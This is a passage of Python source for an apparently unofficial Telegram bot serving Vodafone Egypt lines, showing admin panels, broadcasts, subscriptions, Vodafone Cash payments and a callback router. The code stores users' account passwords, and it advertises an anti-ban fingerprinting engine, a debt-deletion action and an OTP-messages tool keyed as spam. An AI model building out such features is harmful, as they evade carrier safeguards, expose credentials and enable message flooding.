    ("btn:fam_add2days", "➕ تزويد يومين"),
    ("btn:fam_catalog", "🏷️ كتالوج باقات العيلة"),
    ("btn:net_plus", "➕ Plus"),
    ("btn:net_extreme", "⚡ Extreme"),
    ("btn:net_apps", "📱 التطبيقات"),
    ("btn:net_mi", "🎁 MI الشهر التاني"),
    ("btn:net_usage", "📊 تقرير الاستهلاك"),
    ("btn:net_existing", "📦 باقاتك الحالية"),
    ("btn:net_cancel", "❌ إلغاء باقة"),
    ("btn:line_report", "📋 التقرير الشامل"),
    ("btn:line_info", "ℹ️ معلومات الخط"),
    ("btn:line_balance", "💰 تفاصيل الرصيد"),
    ("btn:line_flexprofile", "🧬 بروفايل الفليكس"),
    ("btn:line_loyalty", "⭐ نقاط فودافون"),
    ("btn:line_insights", "📈 تحليلات الخط"),
    ("btn:line_subs", "📦 اشتراكاتك"),
    ("btn:line_due", "💳 المستحق"),
    ("btn:line_moneyback", "💸 MoneyBack"),
    ("btn:line_transfer", "➡️ تحويل رصيد"),
    ("btn:line_flextransfer", "📤 تحويل فليكس"),
    ("btn:line_recharge", "🔋 شحن كارت"),
    ("btn:line_fakka", "🎫 فكة/مارد"),
    ("btn:line_calls", "📞 سجل المكالمات"),
    ("btn:line_pass", "🔑 تغيير الباسورد"),
    ("btn:line_stop", "⛔ إيقاف الخط"),
    ("btn:tool_chat", "💬 شات الدعم"),
    ("btn:tool_truecaller", "🔍 تروكولر"),
    ("btn:tool_wallet", "👛 فحص كاش"),
    ("btn:tool_spam", "📨 رسائل OTP"),
    ("btn:tool_verification", "🔐 مكالمات توثيقية"),
    ("btn:profile_view", "👁️ عرض الملف"),
    ("btn:profile_save", "💾 حفظ التغييرات"),
    ("btn:profile_name", "✏️ الاسم"),
    ("btn:profile_email", "📧 الإيميل"),
    ("btn:profile_birth", "🎂 تاريخ الميلاد"),
    ("btn:profile_gender", "🚻 النوع"),
    ("btn:profile_avatar", "🖼️ الصورة الرمزية"),
    ("btn:acc_numbers", "📱 أرقامي"),
    ("btn:acc_login", "➕ إضافة حساب"),
    ("btn:acc_sub", "💎 اشتراكي"),
    ("btn:acc_trial", "🎁 تجربة"),
    ("btn:acc_history", "📜 سجل عملياتي"),
    ("btn:acc_ref", "🎁 دعوة صديق"),
    ("btn:acc_logout", "🚪 خروج"),
]

UI_ICONS = {UI_MODE_ON: "🟢", UI_MODE_SOON: "⏳", UI_MODE_OFF: "🔴"}


async def show_admin_ui(update: Update, user_id: int, page: int = 0) -> None:
    if not _admin_guard(user_id):
        return
    per_page = 10
    total = len(UI_ITEMS)
    chunk = UI_ITEMS[page * per_page:(page + 1) * per_page]
    lines = [
        "🧩 *مدير الواجهة الديناميكي*",
        "━━━━━━━━━━━━━━━━━━━━━━",
        "🟢 ظاهر | ⏳ قريباً | 🔴 مخفي",
        f"إجمالي العناصر: *{total}* — صفحة {page + 1}/{(total + per_page - 1)//per_page}",
        "",
    ]
    rows = []
    for key, label in chunk:
        mode = get_ui_mode(key)
        lines.append(f"{UI_ICONS.get(mode,'🟢')} {label}")
        rows.append(
            [
                InlineKeyboardButton(
                    ("🟢 " if mode == UI_MODE_ON else "⚪ ") + label[:16],
                    callback_data=f"admin_ui_on:{key}",
                ),
                InlineKeyboardButton("⏳", callback_data=f"admin_ui_soon:{key}"),
                InlineKeyboardButton("🔴", callback_data=f"admin_ui_off:{key}"),
            ]
        )
        rows.append([InlineKeyboardButton(f"✏️ تغيير اسم: {label[:20]}", callback_data=f"admin_ui_rename:{key}")])
    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️", callback_data=f"admin_ui_p:{page-1}"))
    if (page + 1) * per_page < total:
        nav.append(InlineKeyboardButton("➡️", callback_data=f"admin_ui_p:{page+1}"))
    if nav:
        rows.append(nav)
    rows.append([InlineKeyboardButton("♻️ إعادة ضبط الكل", callback_data="admin_ui_reset")])
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def handle_admin_ui_label(update: Update, user_id: int, text: str, data: Dict[str, Any]) -> None:
    key = data.get("key")
    if not key:
        await show_admin_ui(update, user_id)
        return
    set_ui_mode(key, get_ui_mode(key), text.strip()[:40])
    await send_message(update, user_id, f"✅ تم تغيير اسم العنصر لـ *{text.strip()[:40]}*")
    await show_admin_ui(update, user_id)


# ==============================================================================
#  7.24  الخصومات المثبّتة
# ==============================================================================
async def show_admin_fixed(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    items = list_fixed_discounts()
    lines = ["⚙️ *الخصومات المثبّتة (00:05)*", "━━━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    if not items:
        lines.append("ℹ️ مفيش أرقام مضافة.")
    for it in items:
        icon = "🟢" if it.get("is_active") else "🔴"
        lines.append(
            f"{icon} `{it['phone']}` — {it.get('execution_count',0)}/{it.get('max_executions',2)}\n"
            f"   آخر نتيجة: {(it.get('last_result') or '—')[:60]}"
        )
        rows.append(
            [
                InlineKeyboardButton(
                    "⏸️ إيقاف" if it.get("is_active") else "▶️ تشغيل",
                    callback_data=f"admin_fixed_toggle:{it['phone']}",
                ),
                InlineKeyboardButton(f"🗑️ حذف {it['phone'][-4:]}", callback_data=f"admin_fixed_del:{it['phone']}"),
            ]
        )
    rows.append(
        [
            InlineKeyboardButton("➕ إضافة رقم", callback_data="admin_fixed_add"),
            InlineKeyboardButton("⚡ تنفيذ الكل الآن", callback_data="admin_fixed_runall"),
        ]
    )
    rows.append([InlineKeyboardButton("📜 سجل التنفيذ", callback_data="admin_fixed_log")])
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def handle_admin_add_fixed(update: Update, user_id: int, text: str) -> None:
    """الصيغة: 01012345678 كلمةالمرور"""
    parts = text.split()
    if len(parts) < 2:
        await send_message(
            update, user_id,
            "❌ الصيغة: `الرقم كلمة_المرور`\nمثال: `01012345678 mypass123`",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return
    ok, phone_or_err = validate_phone(parts[0])
    if not ok:
        await send_message(update, user_id, phone_or_err, InlineKeyboardMarkup([[cancel_button()]]))
        return
    password = " ".join(parts[1:]).strip()
    clear_state(user_id)
    add_fixed_discount(phone_or_err, password, 2)
    admin_log("FIXED_ADD", f"{mask_phone(phone_or_err)}")
    await send_message(update, user_id, f"✅ تم إضافة `{phone_or_err}` للخصومات المثبّتة.")
    await show_admin_fixed(update, user_id)


async def run_all_fixed_now(update: Update, user_id: int) -> None:
    items = [d for d in list_fixed_discounts() if d.get("is_active")]
    if not items:
        await answer_callback(update, "مفيش أرقام نشطة.", alert=True)
        return
    await send_message(update, user_id, f"⚡ جاري تنفيذ {len(items)} خصم الآن...")
    ok_count = 0
    lines = []
    for it in items:
        try:
            res = await execute_fixed_discount(it["phone"], it.get("password") or "")
            update_fixed_discount_run(it["phone"], bool(res.get("success")), res.get("message", ""))
            if res.get("success"):
                ok_count += 1
            lines.append(f"{'✅' if res.get('success') else '❌'} `{it['phone']}` — {res.get('message','')[:80]}")
        except Exception as exc:  # noqa: BLE001
            lines.append(f"❌ `{it['phone']}` — {str(exc)[:80]}")
        await asyncio.sleep(2)
    await send_message(
        update, user_id,
        f"⚡ *نتيجة التنفيذ الفوري*\n━━━━━━━━━━━━━━━━━━\n"
        f"✅ نجح: *{ok_count}* / {len(items)}\n\n" + "\n".join(lines),
        InlineKeyboardMarkup([[InlineKeyboardButton("🔙 رجوع", callback_data="admin_fixed")]]),
    )


async def action_fixed_add(update: Update, user_id: int, phone: str, password: str) -> None:
    """إضافة خصم مثبّت بعد استلام كلمة المرور من المستخدم."""
    if not is_admin(user_id):
        await send_message(update, user_id, "⛔ غير مصرح.", build_main_menu(user_id))
        return
    add_fixed_discount(phone, password, 2)
    admin_log("FIXED_ADD", f"{mask_phone(phone)}")
    await send_message(update, user_id, f"✅ تم إضافة `{phone}` للخصومات المثبّتة (00:05).")
    await show_admin_fixed(update, user_id)


# ==============================================================================
#  7.25  البث
# ==============================================================================
async def start_admin_broadcast(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    set_state(user_id, "admin_broadcast_text")
    await send_message(
        update, user_id,
        "📢 *بث رسالة*\n━━━━━━━━━━━━━━━━━━\n"
        "ابعت نص الرسالة اللي عايز تبعتها لكل المستخدمين.\n"
        "يدعم *عريض* و `كود`.",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_admin_broadcast(update: Update, user_id: int, text: str) -> None:
    if not _admin_guard(user_id):
        return
    # مراجعة قبل الإرسال (Ultra: منع البث بالخطأ)
    set_state(user_id, "admin_broadcast_confirm", text=text)
    await send_message(
        update,
        user_id,
        "📢 *مراجعة رسالة البث*\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"👥 المستهدفون: *{len(get_all_user_ids())}* مستخدم\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"{text}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "تأكد من الرسالة قبل الإرسال 👇",
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("✅ إرسال للكل", callback_data="admin_bc_go")],
                [InlineKeyboardButton("✏️ إعادة كتابة", callback_data="admin_broadcast")],
                [cancel_button()],
            ]
        ),
    )


async def execute_admin_broadcast(update: Update, user_id: int, text: str) -> None:
    """الإرسال الفعلي بعد تأكيد الأدمن."""
    if not _admin_guard(user_id):
        return
    ids = get_all_user_ids()
    if not ids:
        await send_message(update, user_id, "ℹ️ مفيش مستخدمين.")
        return
    status_msg = await update.effective_chat.send_message(f"📢 جاري البث لـ {len(ids)} مستخدم...")
    ok = 0
    fail = 0
    for i, uid in enumerate(ids, 1):
        try:
            await update.get_bot().send_message(chat_id=uid, text=text, parse_mode=ParseMode.MARKDOWN)
            ok += 1
        except RetryAfter as exc:
            # احترام حدود تليجرام بدل ما نفقد المستخدم
            wait_s = int(getattr(exc, "retry_after", 3) or 3)
            await asyncio.sleep(min(max(wait_s, 1), 30))
            try:
                await update.get_bot().send_message(chat_id=uid, text=text, parse_mode=ParseMode.MARKDOWN)
                ok += 1
            except Exception:
                fail += 1
        except Forbidden:
            fail += 1
        except Exception:
            fail += 1
        if i % 25 == 0:
            try:
                await status_msg.edit_text(f"📢 {i}/{len(ids)} — ✅ {ok} | ❌ {fail}")
            except Exception:
                pass
        await asyncio.sleep(0.05)
    log_broadcast(user_id, text, ok, fail)
    try:
        await status_msg.edit_text(f"✅ *انتهى البث*\n✅ نجح: {ok}\n❌ فشل: {fail}", parse_mode=ParseMode.MARKDOWN)
    except Exception:
        pass
    await show_admin_panel(update, user_id)


# ==============================================================================
#  7.26  قنوات الانضمام
# ==============================================================================
async def show_admin_join(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    enabled = get_setting("force_join_enabled", "0") == "1"
    channels = get_json_setting("force_join_channels", [])
    lines = [
        "🔔 *قنوات الانضمام الإجباري*",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"الحالة: {'🟢 مفعّل' if enabled else '🔴 متوقف'}",
        f"عدد القنوات: *{len(channels)}*",
        "",
    ]
    rows = [
        [
            InlineKeyboardButton(
                "⏸️ إيقاف" if enabled else "▶️ تفعيل",
                callback_data="admin_join_toggle",
            )
        ]
    ]
    for ch in channels:
        lines.append(f"• `{ch}`")
        rows.append([InlineKeyboardButton(f"🗑️ حذف {ch}", callback_data=f"admin_join_del:{ch}")])
    rows.append([InlineKeyboardButton("➕ إضافة قناة", callback_data="admin_join_add")])
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def handle_admin_add_channel(update: Update, user_id: int, text: str) -> None:
    if not _admin_guard(user_id):
        return
    ch = text.strip()
    if not ch.startswith("@") and not ch.lstrip("-").isdigit():
        await send_message(
            update, user_id,
            "❌ ابعت يوزر القناة بـ @ أو ID رقمي.",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return
    channels = get_json_setting("force_join_channels", [])
    if ch not in channels:
        channels.append(ch)
    set_json_setting("force_join_channels", channels)
    clear_state(user_id)
    await send_message(update, user_id, f"✅ تم إضافة القناة `{ch}`.")
    await show_admin_join(update, user_id)


# ==============================================================================
#  7.27  وضع الصيانة
# ==============================================================================
async def show_admin_maintenance(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    enabled = get_setting("maintenance_mode", "0") == "1"
    msg = get_setting("maintenance_message", TXT_MAINTENANCE)
    text = (
        "🛠️ *وضع الصيانة*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"الحالة: {'🟠 مفعّل' if enabled else '🟢 متوقف'}\n\n"
        f"📝 الرسالة الحالية:\n{msg}"
    )
    rows = [
        [
            InlineKeyboardButton(
                "▶️ إيقاف الصيانة" if enabled else "⏸️ تفعيل الصيانة",
                callback_data="admin_maint_toggle",
            )
        ],
        [InlineKeyboardButton("✏️ تعديل الرسالة", callback_data="admin_maint_msg")],
        [InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")],
    ]
    await send_message(update, user_id, text, InlineKeyboardMarkup(rows))


async def handle_admin_maintenance_msg(update: Update, user_id: int, text: str) -> None:
    if not _admin_guard(user_id):
        return
    set_setting("maintenance_message", text.strip()[:1000])
    clear_state(user_id)
    await send_message(update, user_id, "✅ تم تحديث رسالة الصيانة.")
    await show_admin_maintenance(update, user_id)


# ==============================================================================
#  7.28  الحظر
# ==============================================================================
async def show_admin_ban(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    banned = list_banned()
    lines = [f"🚫 *المحظورون* ({len(banned)})", "━━━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    if not banned:
        lines.append("ℹ️ مفيش محظورين.")
    for b in banned[:15]:
        tid = int(b["telegram_id"])
        lines.append(f"• `{tid}` — {(b.get('reason') or 'بدون سبب')[:40]}")
        rows.append([InlineKeyboardButton(f"✅ رفع الحظر {tid}", callback_data=f"admin_unban:{tid}")])
    rows.append(
        [
            InlineKeyboardButton("🚫 حظر ID", callback_data="admin_ban_add"),
            InlineKeyboardButton("✅ رفع حظر ID", callback_data="admin_unban_add"),
        ]
    )
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def handle_admin_ban_id(update: Update, user_id: int, text: str) -> None:
    if not _admin_guard(user_id):
        return
    try:
        tid = int(re.sub(r"\D", "", text))
    except Exception:
        await send_message(update, user_id, "❌ ابعت ID رقمي صحيح.", InlineKeyboardMarkup([[cancel_button()]]))
        return
    clear_state(user_id)
    ban_user(tid, "حظر يدوي من الأدمن")
    admin_log("BAN", str(tid))
    await send_message(update, user_id, f"🚫 تم حظر `{tid}`.")
    await show_admin_ban(update, user_id)


async def handle_admin_unban_id(update: Update, user_id: int, text: str) -> None:
    if not _admin_guard(user_id):
        return
    try:
        tid = int(re.sub(r"\D", "", text))
    except Exception:
        await send_message(update, user_id, "❌ ابعت ID رقمي صحيح.", InlineKeyboardMarkup([[cancel_button()]]))
        return
    clear_state(user_id)
    unban_user(tid)
    admin_log("UNBAN", str(tid))
    await send_message(update, user_id, f"✅ تم رفع الحظر عن `{tid}`.")
    await show_admin_ban(update, user_id)


# ==============================================================================
#  7.29  إدارة الأدمن
# ==============================================================================
async def show_admin_admins(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    admins = list_admins()
    lines = [f"👑 *الأدمن* ({len(admins)})", "━━━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    for aid in admins:
        lvl = get_level(aid)
        icon = "👑" if lvl == "owner" else "🛡️"
        lines.append(f"{icon} `{aid}` — {lvl}")
        if lvl != "owner":
            rows.append([InlineKeyboardButton(f"🗑️ إزالة {aid}", callback_data=f"admin_admin_del:{aid}")])
    rows.append([InlineKeyboardButton("➕ إضافة أدمن", callback_data="admin_admin_add")])
    rows.append([InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def handle_admin_add_admin(update: Update, user_id: int, text: str) -> None:
    if not _admin_guard(user_id):
        return
    try:
        tid = int(re.sub(r"\D", "", text))
    except Exception:
        await send_message(update, user_id, "❌ ابعت ID رقمي صحيح.", InlineKeyboardMarkup([[cancel_button()]]))
        return
    clear_state(user_id)
    if add_admin(tid, user_id):
        admin_log("ADMIN_ADD", str(tid))
        await send_message(update, user_id, f"✅ تم إضافة `{tid}` أدمن.")
        try:
            await update.get_bot().send_message(
                chat_id=tid,
                text="👑 *تم ترقيتك لأدمن في البوت!*\nاستخدم /admin لفتح لوحة التحكم.",
                parse_mode=ParseMode.MARKDOWN,
            )
        except Exception:
            pass
    else:
        await send_message(update, user_id, "ℹ️ المستخدم أدمن بالفعل.")
    await show_admin_admins(update, user_id)


# ==============================================================================
#  7.30  السجل
# ==============================================================================
async def show_admin_logs(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    with get_db_connection() as conn:
        rows_db = conn.execute(
            "SELECT telegram_id, action, details, created_at FROM activity_log ORDER BY id DESC LIMIT 25"
        ).fetchall()
    lines = ["📜 *آخر النشاطات*", "━━━━━━━━━━━━━━━━━━━━━━"]
    if not rows_db:
        lines.append("ℹ️ السجل فاضي.")
    for r in rows_db:
        lines.append(f"• `{r['telegram_id']}` — {r['action']} — {str(r['created_at'])[:16]}")
    await send_message(
        update, user_id, "\n".join(lines),
        InlineKeyboardMarkup([[InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")]]),
    )


# ==============================================================================
#  7.30.1  نسخة احتياطية من قاعدة البيانات
# ==============================================================================
async def send_db_backup(update: Update, user_id: int) -> None:
    """يعمل WAL checkpoint ويرسل ملف القاعدة كنسخة احتياطية."""
    if not _admin_guard(user_id):
        return
    try:
        with get_db_connection() as conn:
            conn.execute("PRAGMA wal_checkpoint(TRUNCATE)")
            conn.commit()
    except Exception:
        pass
    try:
        stamp = now_cairo().strftime("%Y%m%d_%H%M")
        with open(DB_PATH, "rb") as fh:
            await update.get_bot().send_document(
                chat_id=user_id,
                document=fh,
                filename=f"ultimate_backup_{stamp}.db",
                caption=(
                    "🗄️ *نسخة احتياطية كاملة* من قاعدة البيانات\n"
                    f"🕒 {now_cairo().strftime('%Y-%m-%d %H:%M')}"
                ),
                parse_mode=ParseMode.MARKDOWN,
            )
    except Exception as exc:  # noqa: BLE001
        await send_message(
            update,
            user_id,
            f"❌ فشل إرسال النسخة الاحتياطية.\n`{str(exc)[:120]}`",
            build_admin_panel(),
        )


# ==============================================================================
#  7.31  الإعدادات العامة
# ==============================================================================
async def show_admin_settings(update: Update, user_id: int) -> None:
    if not _admin_guard(user_id):
        return
    free = is_free_mode()
    contact = get_setting("support_contact", "@Q9_TV")
    text = (
        "⚙️ *الإعدادات العامة*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🆓 الوضع المجاني: {'🟢 مفعّل (الكل يستخدم)' if free else '🔴 مغلق (اشتراك إجباري)'}\n"
        f"📞 جهة الدعم: {contact}\n"
        f"🧩 الإصدار: {BOT_VERSION}\n"
        f"🕒 التوقيت: {now_cairo().strftime('%Y-%m-%d %H:%M')}"
    )
    rows = [
        [
            InlineKeyboardButton(
                "🔴 إغلاق الوضع المجاني" if free else "🟢 تفعيل الوضع المجاني",
                callback_data="admin_free_toggle",
            )
        ],
        [InlineKeyboardButton("🔙 رجوع للإدارة", callback_data="admin_panel")],
    ]
    await send_message(update, user_id, text, InlineKeyboardMarkup(rows))


# ==============================================================================
#  7.32  اشتراك جديد من الأدمن
# ==============================================================================
async def handle_admin_add_sub(update: Update, user_id: int, text: str) -> None:
    """الصيغة: ID عدد_الأيام"""
    if not _admin_guard(user_id):
        return
    parts = text.split()
    try:
        tid = int(re.sub(r"\D", "", parts[0]))
        days = int(re.sub(r"\D", "", parts[1])) if len(parts) > 1 else 30
    except Exception:
        await send_message(
            update, user_id,
            "❌ الصيغة: `ID عدد_الأيام`\nمثال: `123456789 30`",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return
    clear_state(user_id)
    expiry = add_subscription(tid, days=days, plan="paid")
    admin_log("SUB_ADD", f"{tid} +{days}d")
    await send_message(
        update, user_id,
        f"✅ تم تفعيل اشتراك `{tid}` لمدة {days} يوم.\n📅 ينتهي: {expiry.strftime('%Y-%m-%d %H:%M')}",
    )
    try:
        await update.get_bot().send_message(
            chat_id=tid,
            text=f"💎 *تم تفعيل اشتراكك!*\nالمدة: {days} يوم\nينتهي: {expiry.strftime('%Y-%m-%d %H:%M')}",
            parse_mode=ParseMode.MARKDOWN,
        )
    except Exception:
        pass
    await show_admin_subs(update, user_id)


# ==============================================================================
#  7.33  طلب دفع من المستخدم (فودافون كاش)
# ==============================================================================
async def start_user_payment(update: Update, user_id: int) -> None:
    contact = get_setting("support_contact", "@Q9_TV")
    set_state(user_id, "pay_amount")
    await send_message(
        update, user_id,
        "💳 *الدفع عبر فودافون كاش*\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"📞 للتواصل: {contact}\n\n"
        "1️⃣ حوّل المبلغ على رقم الدعم.\n"
        "2️⃣ ابعت المبلغ اللي حوّلته هنا.\n"
        "3️⃣ بعدها ابعت رقمك اللي حوّلت منه.\n\n"
        "💰 ابعت المبلغ (مثال: 50):",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_user_pay_amount(update: Update, user_id: int, text: str) -> None:
    amount = re.sub(r"[^\d.]", "", text)
    if not amount:
        await send_message(update, user_id, "❌ ابعت مبلغ صحيح.", InlineKeyboardMarkup([[cancel_button()]]))
        return
    set_state(user_id, "pay_sender", amount=amount)
    await send_message(
        update, user_id,
        f"💰 المبلغ: *{amount}* ج.م\n\n📱 ابعت رقمك اللي حوّلت منه:",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_user_pay_sender(update: Update, user_id: int, text: str, data: Dict[str, Any]) -> None:
    amount = data.get("amount")
    sender = re.sub(r"\D", "", text)
    clear_state(user_id)
    if len(sender) < 10:
        await send_message(update, user_id, "❌ رقم غير صحيح.", InlineKeyboardMarkup([[back_button("sec_account")]]))
        return
    req_id = create_payment_request(user_id, amount, sender, "vodafone_cash")
    log_activity(user_id, "payment_request", f"#{req_id} {amount}")
    await send_message(
        update, user_id,
        f"✅ *تم إرسال طلب الدفع* #{req_id}\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"💰 المبلغ: {amount} ج.م\n"
        f"📱 من: `{sender}`\n\n"
        f"⏳ في انتظار مراجعة الإدارة. هيوصلك إشعار بالتفعيل.",
        InlineKeyboardMarkup([[back_button("sec_account")], [back_button()]]),
    )
    # إشعار الأدمن
    for aid in list_admins():
        try:
            await update.get_bot().send_message(
                chat_id=aid,
                text=f"💳 *طلب دفع جديد* #{req_id}\n"
                     f"👤 المستخدم: `{user_id}`\n"
                     f"💰 المبلغ: {amount}\n"
                     f"📱 من: `{sender}`",
                parse_mode=ParseMode.MARKDOWN,
                reply_markup=InlineKeyboardMarkup(
                    [
                        [
                            InlineKeyboardButton("✅ قبول", callback_data=f"admin_pay_ok:{req_id}"),
                            InlineKeyboardButton("❌ رفض", callback_data=f"admin_pay_no:{req_id}"),
                        ]
                    ]
                ),
            )
        except Exception:
            pass


async def handle_admin_pay_amount(update: Update, user_id: int, text: str) -> None:
    """مخصص لو الأدمن دخل مبلغ (غير مستخدم حالياً لكنه آمن)."""
    clear_state(user_id)
    await show_admin_panel(update, user_id)


# ==============================================================================
#  القسم 7 (د) : راوتر الأزرار (Callback Router) — كل زر له معالج
# ==============================================================================

ABOUT_TEXT = (
    "⚡ *ULTIMATE VODAFONE BOT* ⚡\n"
    "━━━━━━━━━━━━━━━━━━━━━━\n"
    f"🧩 الإصدار: {BOT_VERSION}\n"
    "أقوى بوت خدمات فودافون في مصر 🇪🇬\n\n"
    "✨ *المميزات:*\n"
    "• 🛡️ محرك Anti-Ban ببصمة ثابتة لكل رقم\n"
    "• 🔐 جلسات بدون تسجيل خروج (72 ساعة)\n"
    "• 📦 كل الباقات والعروض والخصومات\n"
    "• 👨‍👩‍👧‍👦 إدارة عيلة فليكس بالكامل + كتالوج الباقات\n"
    "• 🌐 باقات الإنترنت والتقارير\n"
    "• ⚙️ تحويل النظام والمديونية\n"
    "• 👤 الملف الشخصي وتحديث البيانات الرقمية\n"
    "• 🧾 تفاصيل الرصيد وبروفايل الفليكس والنقاط\n"
    "• 🛠️ تروكولر / كاش / OTP / شات مباشر\n"
    "• 👑 لوحة إدارة كاملة\n\n"
    "📞 الدعم: " + get_setting("support_contact", "@Q9_TV")
)


def _split_cb(data: str) -> List[str]:
    return data.split(":")


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    if not query or not update.effective_user:
        return
    user_id = update.effective_user.id
    data = query.data or ""
    _ANSWERED_CALLBACK_IDS.discard(id(query))
    auto_answer_task = asyncio.create_task(_auto_answer_callback(update))

    try:
        # ---------------- عام ----------------
        if data == "cancel_action":
            clear_state(user_id)
            CHAT_SESSIONS.pop(user_id, None)
            await send_message(update, user_id, "✅ تم إلغاء العملية.", build_main_menu(user_id))
            return

        # لو المستخدم كان في نص إدخال رقم/باسورد وداس زر تاني، نلغي الحالة عشان مايبعتش حاجة بالغلط
        if not (data in ("acc_login", "new_login") or data.startswith("login_num:")):
            if get_state(user_id) in ("login_phone", "login_password", "ask_password"):
                clear_state(user_id)

        if data == "main_menu":
            if not await check_user_access(update, user_id, is_callback=True):
                return
            await show_main_menu(update, user_id)
            return

        if data == "refresh_dashboard":
            await show_main_menu(update, user_id, force=True)
            return

        if data == "about_bot":
            await send_message(
                update, user_id, ABOUT_TEXT,
                InlineKeyboardMarkup([[back_button()]]),
            )
            return

        if data == "check_join":
            if await check_user_access(update, user_id, is_callback=True):
                await show_main_menu(update, user_id)
            return

        if data.startswith("ui_soon:"):
            key = data.split(":", 1)[1]
            label = get_ui_label(key, "الخدمة دي")
            await send_message(
                update,
                user_id,
                f"⏳ *{label}*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "الخدمة دي جاية قريباً جداً! 🚀\n"
                "تابعنا وهتلاقيها متاحة أول ما تتفتح.",
                InlineKeyboardMarkup([[back_button()]]),
            )
            return

        # ---------------- فحص الوصول لباقي الأزرار ----------------
        if not await check_user_access(update, user_id, is_callback=True):
            return

        # شبكة أمان الجلسة: تجديد التوكن تلقائياً لو قرب يخلص
        await ensure_fresh_token(user_id)

        # ---------------- الأقسام ----------------
        if data.startswith("sec_"):
            section = data[4:]
            if section in SECTION_BUILDERS:
                await show_section(update, user_id, section)
            else:
                await show_main_menu(update, user_id)
            return

        # ---------------- تسجيل الدخول ----------------
        if data == "new_login":
            set_state(user_id, "login_phone")
            await send_message(
                update, user_id,
                "🔐 *تسجيل دخول جديد*\n━━━━━━━━━━━━━━━━━━\n"
                "ابعت رقم فودافون بتاعك (11 رقم):\nمثال: `01012345678`",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data.startswith("login_num:"):
            phone = data.split(":", 1)[1]
            set_state(user_id, "login_password", phone=phone)
            await send_message(
                update, user_id,
                f"📱 الرقم: `{phone}`\n🔑 ابعت كلمة المرور:",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data.startswith("use_num:"):
            phone = data.split(":", 1)[1]
            await action_use_number(update, user_id, phone)
            return

        if data.startswith("del_num:"):
            phone = data.split(":", 1)[1]
            await action_delete_number(update, user_id, phone)
            return

        # ---------------- تحويل النظام ----------------
        if data == "sys_normal14":
            await action_system_convert(update, user_id, False)
            return

        if data == "sys_slow14":
            await action_system_convert(update, user_id, True)
            return

        if data == "sys_debt21000":
            await action_delete_debt(update, user_id)
            return

        # ---------------- الباقات ----------------
        if data == "pkg_flex_2021":
            await send_message(
                update, user_id,
                "🧬 *باقات فليكس 2021*\n━━━━━━━━━━━━━━━━━━\nاختار الباقة 👇",
                build_flex_prices_menu("2021"),
            )
            return

        if data == "pkg_flex_2024":
            await send_message(
                update, user_id,
                "🧬 *باقات فليكس 2024*\n━━━━━━━━━━━━━━━━━━\nاختار الباقة 👇",
                build_flex_prices_menu("2024"),
            )
            return

        if data.startswith("flex_buy:"):
            parts = data.split(":")
            if len(parts) >= 3:
                system, price = parts[1], parts[2]
                await show_confirm(
                    update,
                    user_id,
                    "تفعيل باقة فليكس",
                    f"🧬 النظام: *{system}*\n"
                    f"💎 الباقة: *{price} جنيه*\n"
                    "💰 هيتخصم المبلغ من رصيد الخط.",
                    f"flex_ok:{system}:{price}",
                    "sec_packages",
                )
            return

        if data.startswith("flex_ok:"):
            parts = data.split(":")
            if len(parts) >= 3:
                try:
                    price_int = int(parts[2])
                except Exception:
                    await answer_callback(update, "❌ بيانات غير صحيحة.", alert=True)
                    return
                await action_flex_buy(update, user_id, parts[1], price_int)
            return

        if data == "pkg_discount":
            user = get_user(user_id)
            if not user:
                await show_login_screen(update, user_id)
                return
            password = get_saved_password(user_id, user["phone"])
            if not password:
                await ensure_password(update, user_id, user["phone"], "discount", {})
                return
            await action_flex_discount(update, user_id, user["phone"], password, None)
            return

        if data.startswith("disc_offer:"):
            idx = int(data.split(":")[1])
            offers = ctx_get(user_id, "discount_offers") or []
            login_data = ctx_get(user_id, "discount_login")
            if idx >= len(offers) or not login_data:
                await answer_callback(update, "العرض غير متاح.", alert=True)
                return
            if not claim_action(user_id, "disc_offer"):
